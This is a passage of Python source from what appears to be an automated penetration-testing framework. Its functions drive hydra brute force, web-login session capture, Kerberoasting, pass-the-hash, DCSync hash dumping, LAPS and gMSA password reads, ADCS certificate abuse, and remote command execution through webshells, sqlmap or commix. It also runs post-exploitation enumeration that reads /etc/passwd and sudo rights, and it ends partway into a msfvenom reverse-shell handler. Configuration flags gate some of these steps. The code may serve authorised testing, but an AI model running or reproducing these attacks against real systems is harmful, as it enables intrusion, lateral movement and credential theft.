    host = intent.target
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    out = ctx.artifact_dir(intent)
    cmd = Command(label="mysql_login", tool="mysql",
                  argv=["-h", host, "-u", username, f"-p{password}", "--connect-timeout", "10",
                        "-e", "SELECT 1"],
                  targets=[_bare_host(host)], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("credential_validation", 120))
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    valid = result.succeeded
    public = {"protocol": "mysql", "host": host, "username": username, "domain": "",
              "valid": valid, "admin": valid, "intent": intent.id}
    result.status = "ok"
    result.summary = f"mysql credentials for {username}@{host}: " + ("valid" if valid else "not accepted")
    result.facts.append(IntentFact("credential.validated", public, "credential_validation"))
    result.assets.append(AssetCandidate("credential", f"credential:mysql:{host}:{username}",
                                        {**public, "password": password}, sensitive=True))
    result.artifacts = {**public, "password": "***"}
    result.sensitive = True
    return result


def bruteforce(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    host = intent.target
    protocol = intent.payload.get("protocol")
    username = intent.payload.get("username")
    wordlist = intent.payload.get("wordlist")
    if protocol not in ("ftp", "ssh", "smb", "mysql"):
        raise IntentError(f"unsupported brute-force protocol {protocol!r}")
    if not username or not wordlist:
        raise IntentError("bruteforce needs a username and a wordlist")
    out = ctx.artifact_dir(intent)
    results = out / "hydra.txt"
    argv = ["-l", username, "-P", wordlist, "-f", "-o", str(results), f"{protocol}://{host}"]
    if protocol == "ssh":
        argv += ["-t", "4"]
    cmd = Command(label="bruteforce", tool="hydra", argv=argv, targets=[_bare_host(host)],
                  timeout=ctx.app.config.offensive.timeouts.get("bruteforce", 1200))
    result = ctx.run(cmd, out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        result.status = "ok"
        result.summary = f"brute force ({username} over {protocol} on {host}): no password found"
        result.limitations.append("the wordlist did not yield a valid password")
        result.artifacts = {"found": False}
        return result
    text = ctx.read_text(results, 512_000) + "\n" + ctx.read_text(result.stdout_path, 512_000)
    found = _hydra_password(text)
    if found:
        result.assets.append(AssetCandidate(
            "credential", f"credential:bruteforce:{protocol}:{host}:{username}",
            {"username": username, "password": found, "host": _bare_host(host),
             "protocol": protocol, "candidate": False, "valid": True}, sensitive=True))
        result.summary = f"brute force found {protocol} password for {username}@{host}"
        result.sensitive = True
    else:
        result.summary = f"brute force ({username} over {protocol} on {host}): no password found"
    result.artifacts = {"found": bool(found)}
    return result


def authenticated_scan(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    out = ctx.artifact_dir(intent)
    wordlists = _wordlists(ctx)
    if not wordlists:
        return ToolOutcome(status="failed", summary="no content-discovery wordlist found",
                           error="set offensive.wordlist or install a wordlist", limitations=["no authenticated scan ran"])
    host = urlparse(url).hostname or url
    wordlist = wordlists[0]
    results = out / "gobuster-auth.txt"
    cmd = Command(label="authenticated_scan", tool="gobuster",
                  argv=["dir", "-u", url, "-w", str(wordlist), "-U", username, "-P", password,
                        "-q", "-k", "--no-error", "-t", "10", "--timeout", "10s", "-o", str(results)],
                  targets=[host], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("authenticated_scan", 600))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        result.status = "ok"
        result.summary = f"authenticated scan on {url} returned nothing (credentials may be invalid)"
        result.limitations.append("the supplied credentials did not unlock additional content")
        result.artifacts = {"count": 0}
        result.sensitive = True
        return result
    text = ctx.read_text(results, 1_000_000)
    found = _parse_gobuster(text)
    for item in found:
        full = url.rstrip("/") + item["path"]
        result.assets.append(AssetCandidate("endpoint", full, {
            "url": full, "status": item["status"], "size": item["size"], "authenticated": True}))
    result.summary = f"authenticated content discovery on {url}: {len(found)} path(s)"
    result.facts.append(IntentFact("auth.scan", {"url": url, "count": len(found), "paths": found[:500]},
                                   "authenticated_scan"))
    result.artifacts = {"count": len(found), "results": results.name}
    result.sensitive = True
    return result


_HIDDEN_INPUT_RE = re.compile(r"(?is)<input\b[^>]*\btype\s*=\s*[\"']hidden[\"'][^>]*>")


def _login_form(body: str, base_url: str) -> dict | None:
    for m in _FORM_RE.finditer(body):
        block = m.group(0)
        action = _ACTION_RE.search(block)
        method = _METHOD_RE.search(block)
        names = [nm.group(1) for nm in _INPUT_RE.finditer(block)]
        lower = {n.lower() for n in names}
        if not ((lower & set(_USERNAME_FIELDS)) and (lower & set(_PASSWORD_FIELDS))):
            continue
        action_url = urljoin(base_url, action.group(1).strip()) if action and action.group(1).strip() else base_url
        hidden = {}
        for hm in _HIDDEN_INPUT_RE.finditer(block):
            tag = hm.group(0)
            nm = re.search(r"(?is)\bname\s*=\s*[\"']([^\"']+)[\"']", tag)
            val = re.search(r"(?is)\bvalue\s*=\s*[\"']([^\"']*)[\"']", tag)
            if nm:
                hidden[nm.group(1)] = val.group(1) if val else ""
        return {"action": action_url, "method": (method.group(1) if method else "get").upper(),
                "fields": names, "hidden": hidden}
    return None


def _form_post_body(form: dict, username: str, password: str) -> str:
    pairs = []
    for name in form["fields"]:
        low = name.lower()
        if low in _USERNAME_FIELDS:
            pairs.append((name, username))
        elif low in _PASSWORD_FIELDS:
            pairs.append((name, password))
        else:
            pairs.append((name, name))
    for name, value in form["hidden"].items():
        pairs.append((name, value))
    return urlencode(pairs)


def _cookie_value(set_cookie: str | None) -> str | None:
    if not set_cookie:
        return None
    return set_cookie.splitlines()[0].split(";", 1)[0].strip() or None


def _login_success(status, location, body, base_url) -> bool:
    lowered = body.lower()
    if any(marker in lowered for marker in ("login failed", "incorrect", "invalid credentials", "wrong password")):
        return False
    if status and 300 <= status < 400:
        loc = (location or "").lower()
        return "login" not in loc and "signin" not in loc
    if status == 200:
        return _login_form(body, base_url) is None
    return False


def web_login(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    url = intent.target
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    out = ctx.artifact_dir(intent)
    host = urlparse(url).hostname or url
    cookie = _cookie(ctx, host)
    page_headers = out / "login-page.headers"
    page_body = out / "login-page.body"
    argv = ["-sS", "-k", "--max-time", "20", "-D", str(page_headers), "-o", str(page_body), "-w", "%{http_code}"]
    if cookie:
        argv += ["-H", f"Cookie: {cookie}"]
    argv += [url]
    first = ctx.run(Command(label="web_login", tool="curl", argv=argv, targets=[host],
                            timeout=ctx.app.config.offensive.timeouts.get("web_login", 60)), out_dir=out)
    if first.status in ("unavailable", "timeout", "cancelled", "scope"):
        return first
    if not first.succeeded:
        return first
    body_text = ctx.read_text(page_body, 512_000)
    headers = ctx.read_text(page_headers, 256_000)
    session_cookie = _cookie_value(_header(headers, "set-cookie")) or cookie
    form = _login_form(body_text, url)
    if form is None:
        return ToolOutcome(status="failed", summary=f"no login form on {url}",
                           error="web_login needs a page with a username+password form",
                           limitations=["no web login ran"])
    post_data = _form_post_body(form, username, password)
    post_headers = out / "login-post.headers"
    post_body = out / "login-post.body"
    argv = ["-sS", "-k", "--max-time", "20", "-X", "POST", "-d", post_data,
            "-D", str(post_headers), "-o", str(post_body), "-w", "%{http_code}"]
    if session_cookie:
        argv += ["-H", f"Cookie: {session_cookie}"]
    argv += [form["action"]]
    result = ctx.run(Command(label="web_login", tool="curl", argv=argv, targets=[host], redact=[password],
                             timeout=ctx.app.config.offensive.timeouts.get("web_login", 60)), out_dir=out)
    if result.status in ("unavailable", "timeout", "cancelled", "scope"):
        return result
    if not result.succeeded:
        return result
    status = _int(ctx.read_text(result.stdout_path, 4096).strip())
    post_headers_text = ctx.read_text(post_headers, 256_000)
    post_body_text = ctx.read_text(post_body, 512_000)
    location = _header(post_headers_text, "location")
    success = _login_success(status, location, post_body_text, url)
    cookie_value = _cookie_value(_header(post_headers_text, "set-cookie")) or session_cookie
    if success and cookie_value:
        result.assets.append(AssetCandidate("session", f"session:http:{host}",
                                            {"host": host, "url": url, "cookie": cookie_value, "via": "web_login"},
                                            sensitive=True))
    result.assets.append(AssetCandidate("credential", f"credential:http:{host}:{username}",
                                        {"username": username, "password": password, "host": host,
                                         "protocol": "http", "valid": success}, sensitive=True))
    result.facts.append(IntentFact("web.login", {"success": success, "username": username}, "web_login"))
    result.summary = f"web login as {username} on {host}: " + ("authenticated" if success else "failed")
    result.artifacts = {"logged_in": success}
    result.sensitive = True
    if not success:
        result.limitations.append("login failed; the credential may be wrong or a CSRF token blocked the attempt")
    return result


def lateral_exec(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_post_exploitation:
        return ToolOutcome(status="failed", summary="post-exploitation is disabled by configuration",
                           error="offensive.allow_post_exploitation is false")
    command = intent.payload.get("command", "")
    if command not in SAFE_EXEC_COMMANDS:
        raise IntentError(f"lateral_exec only permits read-only commands: {', '.join(SAFE_EXEC_COMMANDS)}")
    protocol = intent.payload.get("protocol")
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    domain = intent.payload.get("domain", "")
    host = intent.target
    if protocol not in ("smb", "winrm", "ssh"):
        raise IntentError(f"unsupported lateral-exec protocol {protocol!r}")
    if not username or password is None:
        raise IntentError("lateral_exec needs a validated username and password")
    out = ctx.artifact_dir(intent)
    argv = [protocol, host, "-u", username, "-p", password, "-x", command]
    if domain:
        argv += ["-d", domain]
    cmd = Command(label="lateral_exec", tool="netexec", argv=argv, targets=[host], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("lateral_exec", 180))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    value = {"intent_type": "lateral_exec", "protocol": protocol, "host": host, "username": username,
             "command": command, "output": _clip(text, 4000)}
    result.facts.append(IntentFact("lateral.exec", value, "lateral_exec"))
    result.summary = f"{protocol} `{command}` on {host} as {username}"
    result.artifacts = {"protocol": protocol, "host": host, "command": command}
    result.sensitive = True
    return result


def ad_recon(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    """Read-only AD credential-graph enumeration over netexec LDAP (delegation, gMSA).

    This only *reads* directory attributes the authenticated account is already permitted to see;
    it never modifies the directory and never dumps credentials beyond what the account can read.
    """
    host = _bare_host(intent.target)
    domain = intent.payload.get("domain")
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    out = ctx.artifact_dir(intent)
    observed: list[dict] = []
    last: ToolOutcome | None = None
    queries = (
        ("unconstrained_delegation", r"TRUSTED_FOR_DELEGATION|Unconstrained|trusted for delegation",
         ["--trusted-for-delegation"]),
        ("gmsa_account", r"gMSA|Group Managed Service", ["--gmsa"]),
    )
    for label, marker, flags in queries:
        argv = ["ldap", host, "-u", username, "-p", password]
        if domain:
            argv += ["-d", domain]
        argv += flags
        last = ctx.run(Command(label="ad_recon", tool="netexec", argv=argv, targets=[host],
                               redact=[password],
                               timeout=ctx.app.config.offensive.timeouts.get("ad_recon", 180)),
                       out_dir=out)
        if last.status in ("unavailable", "timeout", "cancelled", "scope"):
            return last
        if not last.succeeded:
            continue
        text = ctx.read_text(last.stdout_path, 2_000_000) + "\n" + ctx.read_text(last.stderr_path, 500_000)
        if re.search(marker, text, re.I):
            accounts = _ad_accounts(text)
            observed.append({"type": label, "accounts": accounts, "evidence": _clip(text, 4000)})
    outcome = last if last is not None else ToolOutcome(status="ok")
    outcome.status = "ok"
    outcome.sensitive = bool(observed)
    for item in observed:
        value = {"type": item["type"], "host": host, "domain": domain,
                 "account": (item["accounts"][0] if item["accounts"] else ""),
                 "detail": ", ".join(item["accounts"][:5]), "evidence": item["evidence"]}
        outcome.assets.append(AssetCandidate("ad_observation", f"ad:{host}:{item['type']}", value, sensitive=True))
        outcome.facts.append(IntentFact(f"ad.{item['type']}", value, "ad_recon"))
    outcome.summary = f"AD credential-graph recon on {host}: {len(observed)} observation(s)"
    outcome.artifacts = {"observations": len(observed), "types": [o["type"] for o in observed]}
    if not observed:
        outcome.limitations.append("no delegation/gMSA posture observed; this does not prove absence")
    return outcome


def _ad_accounts(text: str) -> list[str]:
    found = []
    for line in text.splitlines():
        parts = line.strip().split()
        if not parts:
            continue
        token = parts[0].rstrip(":")
        if re.fullmatch(r"[A-Za-z0-9._@\\$-]{1,64}", token):
            found.append(token)
    return list(dict.fromkeys(found))[:100]


def kerberoast(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    domain = intent.payload.get("domain")
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    hashes = out / "kerberoast.txt"
    cmd = Command(label="kerberoast", tool="impacket-getuserspns",
                  argv=[f"{domain}/{username}:{password}", "-dc-ip", host, "-request",
                        "-outputfile", str(hashes)],
                  targets=[host], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("kerberoast", 300))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(hashes, ctx.app.config.offensive.max_output_bytes)
    found = re.findall(r"\$krb5tgs\$[^\s]+", text)
    for h in found:
        result.facts.append(IntentFact("kerberoast.hash",
                                       {"hash": h, "domain": domain, "username": username}, "kerberoast"))
        result.assets.append(AssetCandidate(
            "hash", f"hash:tgs:{username}@{domain}",
            {"hash": h, "kind": "tgs", "username": username, "domain": domain}, sensitive=True))
    result.summary = f"Kerberoasting {host}: {len(found)} TGS hash(es)"
    result.sensitive = True
    result.artifacts = {"hashes": len(found), "results": hashes.name}
    if not found:
        result.limitations.append("no service tickets returned (the account may have no SPNs)")
    return result


def pass_the_hash(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_pass_the_hash:
        return ToolOutcome(status="failed", summary="pass-the-hash is disabled by configuration",
                           error="offensive.allow_pass_the_hash is false", limitations=["no lateral movement ran"])
    command = intent.payload.get("command", "whoami")
    if command not in SAFE_EXEC_COMMANDS:
        raise IntentError(f"pass_the_hash only permits {', '.join(SAFE_EXEC_COMMANDS)}")
    protocol = intent.payload.get("protocol", "smb")
    username = intent.payload.get("username")
    hash_value = intent.payload.get("hash")
    domain = intent.payload.get("domain", "")
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    argv = [protocol, host, "-u", username, "-H", hash_value, "-x", command]
    if domain:
        argv += ["-d", domain]
    cmd = Command(label="pass_the_hash", tool="netexec", argv=argv, targets=[host],
                  redact=[hash_value], timeout=ctx.app.config.offensive.timeouts.get("pass_the_hash", 180))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    value = {"intent_type": "pass_the_hash", "protocol": protocol, "host": host, "username": username,
             "command": command, "output": _clip(text, 4000)}
    result.facts.append(IntentFact("lateral.pth", value, "pass_the_hash"))
    result.summary = f"{protocol} `{command}` on {host} as {username} (pass-the-hash)"
    result.artifacts = {"protocol": protocol, "host": host, "command": command}
    result.sensitive = True
    return result


def dcsync(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_dcsync:
        return ToolOutcome(status="failed", summary="DCSync is disabled by configuration",
                           error="offensive.allow_dcsync is false", limitations=["no credentials replicated"])
    domain = intent.payload.get("domain")
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    dump = out / "secretsdump"
    cmd = Command(label="dcsync", tool="impacket-secretsdump",
                  argv=[f"{domain}/{username}:{password}@{host}", "-just-dc", "-outputfile", str(dump)],
                  targets=[host], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("dcsync", 300))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    hashes = []
    for m in re.finditer(r"^([^:\s]+):\d+:[A-Fa-f0-9]{32}:([A-Fa-f0-9]{32}):::", text, re.M):
        user, nt = m.group(1), m.group(2)
        hashes.append({"username": user, "nt": nt})
        if nt.lower() != "31d6cfe0d16ae931b73c59d7e0c089c0":  # empty-password marker
            result.assets.append(AssetCandidate(
                "hash", f"hash:nt:{user}@{domain}",
                {"hash": nt, "kind": "nt", "username": user, "domain": domain, "host": host}, sensitive=True))
    result.facts.append(IntentFact("dcsync.hashes", {"count": len(hashes), "domain": domain}, "dcsync"))
    result.summary = f"DCSync on {host}: {len(hashes)} account hash(es) replicated"
    result.sensitive = True
    result.artifacts = {"accounts": len(hashes), "dump": dump.name}
    if not hashes:
        result.limitations.append("no hashes returned (the account may lack DCSync rights)")
    return result


def _ad_secret_pairs(text: str) -> list[tuple[str, str]]:
    """Defensive ``account:secret`` / ``account secret`` extractor for LDAP secret dumps.

    netexec's ``--laps``/``--gmsa`` output is a table whose last two columns are the account and the
    secret; this is best-effort against that shape and plain ``name:secret`` lines.
    """
    pairs: list[tuple[str, str]] = []
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        if ":" in line:
            left, _, right = line.partition(":")
        else:
            parts = line.split()
            if len(parts) < 2:
                continue
            left, right = parts[-2], parts[-1]
        left, right = left.strip(), right.strip()
        if not re.fullmatch(r"[A-Za-z0-9._@\\$-]{1,128}", left):
            continue
        if not right or not re.fullmatch(r"[A-Za-z0-9._/+=-]{1,512}", right):
            continue
        if right.startswith(("[", "*", "<")):
            continue
        pairs.append((left, right))
    return pairs


def gmsa_read(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_laps_gmsa_read:
        return ToolOutcome(status="failed", summary="gMSA password read is disabled by configuration",
                           error="offensive.allow_laps_gmsa_read is false", limitations=["no gMSA password read"])
    domain = intent.payload.get("domain")
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    account = intent.payload.get("account")
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    argv = ["ldap", host, "-u", username, "-p", password, "--gmsa"]
    if domain:
        argv += ["-d", domain]
    cmd = Command(label="gmsa_read", tool="netexec", argv=argv, targets=[host], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("gmsa_read", 180))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    secrets = [(a, s) for a, s in _ad_secret_pairs(text) if not account or a == account]
    for a, s in secrets:
        result.assets.append(AssetCandidate("hash", f"hash:gmsa:{a}@{domain}",
                                            {"hash": s, "kind": "gmsa", "username": a, "domain": domain,
                                             "host": host}, sensitive=True))
    result.facts.append(IntentFact("gmsa.password_read", {"count": len(secrets), "domain": domain}, "gmsa_read"))
    result.summary = f"gMSA password read on {host}: {len(secrets)} account(s)"
    result.sensitive = bool(secrets)
    result.artifacts = {"accounts": len(secrets)}
    if not secrets:
        result.limitations.append("no gMSA passwords returned (the account may lack read rights)")
    return result


def laps_read(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_laps_gmsa_read:
        return ToolOutcome(status="failed", summary="LAPS password read is disabled by configuration",
                           error="offensive.allow_laps_gmsa_read is false", limitations=["no LAPS password read"])
    domain = intent.payload.get("domain")
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    account = intent.payload.get("account")
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    argv = ["ldap", host, "-u", username, "-p", password, "--laps"]
    if domain:
        argv += ["-d", domain]
    cmd = Command(label="laps_read", tool="netexec", argv=argv, targets=[host], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("laps_read", 180))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    secrets = [(a, s) for a, s in _ad_secret_pairs(text) if not account or a == account]
    for a, s in secrets:
        result.assets.append(AssetCandidate("hash", f"hash:laps:{a}@{domain}",
                                            {"hash": s, "kind": "laps", "username": a, "domain": domain,
                                             "host": host}, sensitive=True))
    result.facts.append(IntentFact("laps.password_read", {"count": len(secrets), "domain": domain}, "laps_read"))
    result.summary = f"LAPS password read on {host}: {len(secrets)} computer(s)"
    result.sensitive = bool(secrets)
    result.artifacts = {"computers": len(secrets)}
    if not secrets:
        result.limitations.append("no LAPS passwords returned (the account may lack read rights)")
    return result


def adcs_enrol(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_adcs_enrolment:
        return ToolOutcome(status="failed", summary="ADCS enrolment is disabled by configuration",
                           error="offensive.allow_adcs_enrolment is false", limitations=["no certificate requested"])
    domain = intent.payload.get("domain")
    username = intent.payload.get("username")
    password = intent.payload.get("password")
    ca = intent.payload.get("ca")
    template = intent.payload.get("template")
    upn = intent.payload.get("upn")
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    argv = ["req", "-username", f"{username}@{domain}", "-password", password, "-ca", ca,
            "-template", template, "-upn", upn, "-dc-ip", host]
    cmd = Command(label="adcs_enrol", tool="certipy", argv=argv, targets=[host], redact=[password],
                  timeout=ctx.app.config.offensive.timeouts.get("adcs_enrol", 300))
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    pfx = None
    m = re.search(r"Saved certificate(?: and private key)?(?: to)?\s+(\S+\.pfx)", text)
    if m:
        pfx = m.group(1)
    obtained = bool(re.search(r"Saved certificate|Saved TGT|Got certificate", text, re.I))
    if obtained:
        result.assets.append(AssetCandidate("hash", f"hash:adcs:{upn}@{domain}",
                                            {"hash": pfx or "certificate", "kind": "adcs", "username": upn,
                                             "domain": domain, "host": host, "template": template,
                                             "ca": ca}, sensitive=True))
    result.facts.append(IntentFact("adcs.certificate", {"obtained": obtained, "template": template}, "adcs_enrol"))
    result.summary = f"ADCS enrolment on {host}: certificate {'obtained' if obtained else 'not obtained'} (template {template})"
    result.sensitive = obtained
    result.artifacts = {"obtained": obtained, "template": template, "ca": ca}
    return result


def rce_command(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_post_exploitation:
        return ToolOutcome(status="failed", summary="post-exploitation is disabled by configuration",
                           error="offensive.allow_post_exploitation is false", limitations=["no command ran"])
    vector = intent.payload.get("vector")
    command = intent.payload.get("command", "id")
    if command not in SAFE_EXEC_COMMANDS:
        raise IntentError(f"rce_command only permits {', '.join(SAFE_EXEC_COMMANDS)}")
    url = intent.target
    host = urlparse(url).hostname or url
    out = ctx.artifact_dir(intent)
    if vector == "webshell":
        cmd = Command(label="rce_command", tool="curl",
                      argv=["-sS", "-k", "--max-time", "20", f"{url}?cmd={command}"],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("rce_command", 60))
    elif vector == "sqlmap":
        cmd = Command(label="rce_command", tool="sqlmap",
                      argv=["-u", url, "--batch", "--os-cmd", command, "--output-dir", str(out / "sqlmap")],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("rce_command", 600))
    elif vector == "commix":
        cmd = Command(label="rce_command", tool="commix",
                      argv=["--url", url, "--batch", "--os-cmd", command, "--output-dir", str(out / "commix")],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("rce_command", 600))
    else:
        raise IntentError(f"unsupported rce_command vector {vector!r}")
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    confirmed = bool(re.search(r"uid=\d+\(|nt authority|desktop-[a-z0-9]+|[A-Za-z0-9_.\-]+\\\\[A-Za-z0-9_]", text, re.I))
    value = {"vector": vector, "url": url, "host": host, "command": command,
             "confirmed": confirmed, "output": _clip(text, 4000)}
    result.facts.append(IntentFact("rce.command", value, "rce_command"))
    result.assets.append(AssetCandidate("foothold", f"foothold:{vector}:{host}", value, sensitive=True))
    result.summary = f"RCE `{command}` via {vector} on {host}: " + ("foothold" if confirmed else "unconfirmed")
    result.artifacts = {"vector": vector, "host": host, "command": command, "confirmed": confirmed}
    result.sensitive = True
    if not confirmed:
        result.limitations.append("command output did not look like a shell response")
    return result


POST_ENUM_COMMANDS = ("id; uname -a; hostname; cat /etc/passwd 2>/dev/null; "
                      "sudo -l 2>/dev/null; ip addr 2>/dev/null; ps aux 2>/dev/null")


def post_recon(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_post_exploitation:
        return ToolOutcome(status="failed", summary="post-exploitation is disabled by configuration",
                           error="offensive.allow_post_exploitation is false", limitations=["no enumeration ran"])
    vector = intent.payload.get("vector")
    url = intent.target
    host = urlparse(url).hostname or url
    out = ctx.artifact_dir(intent)
    if vector == "webshell":
        cmd = Command(label="post_recon", tool="curl",
                      argv=["-sS", "-k", "--max-time", "30", f"{url}?cmd={quote(POST_ENUM_COMMANDS, safe='')}"],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("post_recon", 90))
    elif vector == "sqlmap":
        cmd = Command(label="post_recon", tool="sqlmap",
                      argv=["-u", url, "--batch", "--os-cmd", POST_ENUM_COMMANDS, "--output-dir", str(out / "sqlmap")],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("post_recon", 600))
    elif vector == "commix":
        cmd = Command(label="post_recon", tool="commix",
                      argv=["--url", url, "--batch", "--os-cmd", POST_ENUM_COMMANDS, "--output-dir", str(out / "commix")],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("post_recon", 600))
    else:
        raise IntentError(f"unsupported post_recon vector {vector!r}")
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    creds, hashes = _harvest_creds_and_hashes(text, host, "post_recon")
    for c in creds:
        result.assets.append(c)
    for h in hashes:
        result.assets.append(h)
    users = re.findall(r"(?m)^([A-Za-z_][A-Za-z0-9_.-]*):x:\d+:\d+:", text)
    os_line = next((ln for ln in text.splitlines() if "Linux" in ln or "uname" in ln), "")
    value = {"host": host, "vector": vector, "users": users[:100], "os": os_line[:200],
             "evidence": _clip(text, 8000)}
    result.facts.append(IntentFact("post.recon", value, "post_recon"))
    result.assets.append(AssetCandidate("system", f"system:{host}", value, sensitive=True))
    result.summary = f"post-exploitation enumeration on {host} via {vector}: {len(users)} user(s)"
    result.sensitive = True
    result.artifacts = {"host": host, "vector": vector, "users": len(users)}
    return result


PRIVESC_COMMANDS = ("id; uname -a; sudo -l 2>/dev/null; "
                    "find / -perm -4000 -type f 2>/dev/null; "
                    "getcap -r / 2>/dev/null; cat /etc/crontab 2>/dev/null")


def local_privesc_check(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_post_exploitation:
        return ToolOutcome(status="failed", summary="post-exploitation is disabled by configuration",
                           error="offensive.allow_post_exploitation is false", limitations=["no privesc check ran"])
    vector = intent.payload.get("vector")
    url = intent.target
    host = urlparse(url).hostname or url
    out = ctx.artifact_dir(intent)
    if vector == "webshell":
        cmd = Command(label="local_privesc_check", tool="curl",
                      argv=["-sS", "-k", "--max-time", "60", f"{url}?cmd={quote(PRIVESC_COMMANDS, safe='')}"],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("local_privesc_check", 120))
    elif vector == "sqlmap":
        cmd = Command(label="local_privesc_check", tool="sqlmap",
                      argv=["-u", url, "--batch", "--os-cmd", PRIVESC_COMMANDS, "--output-dir", str(out / "sqlmap")],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("local_privesc_check", 900))
    elif vector == "commix":
        cmd = Command(label="local_privesc_check", tool="commix",
                      argv=["--url", url, "--batch", "--os-cmd", PRIVESC_COMMANDS, "--output-dir", str(out / "commix")],
                      targets=[host], timeout=ctx.app.config.offensive.timeouts.get("local_privesc_check", 900))
    else:
        raise IntentError(f"unsupported local_privesc_check vector {vector!r}")
    result = ctx.run(cmd, out_dir=out)
    if not result.succeeded:
        return result
    text = ctx.read_text(result.stdout_path, 2_000_000) + "\n" + ctx.read_text(result.stderr_path, 500_000)
    suid = re.findall(r"(?m)^(/[\w./+-]+)$", text)
    caps = re.findall(r"(?m)^(/[\w./+-]+)\s+(cap_\w+.*)$", text)
    sudo_all = bool(re.search(r"NOPASSWD|may run|\(ALL", text))
    kernel = next((ln for ln in text.splitlines() if "Linux" in ln or "GNU" in ln), "")
    value = {"host": host, "vector": vector, "suid": suid[:100], "capabilities": caps[:50],
             "sudo": sudo_all, "kernel": kernel[:200], "evidence": _clip(text, 8000)}
    result.facts.append(IntentFact("privesc.candidates", value, "local_privesc_check"))
    result.assets.append(AssetCandidate("privesc", f"privesc:{host}", value, sensitive=True))
    result.summary = (f"local privesc check on {host}: {len(suid)} SUID, "
                      f"{len(caps)} capability(s), sudo={'yes' if sudo_all else 'no'}")
    result.sensitive = True
    result.artifacts = {"host": host, "suid": len(suid), "capabilities": len(caps), "sudo": sudo_all}
    return result


def reverse_shell(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_exploitation:
        return ToolOutcome(status="failed", summary="exploitation is disabled by configuration",
                           error="offensive.allow_exploitation is false", limitations=["no handler started"])
    payload = intent.payload.get("payload")
    lhost = intent.payload.get("lhost")
    lport = intent.payload.get("lport")
    host = _bare_host(intent.target)
    out = ctx.artifact_dir(intent)
    payload_file = out / "payload.bin"
    gen = Command(label="reverse_shell_msfvenom", tool="msfvenom",
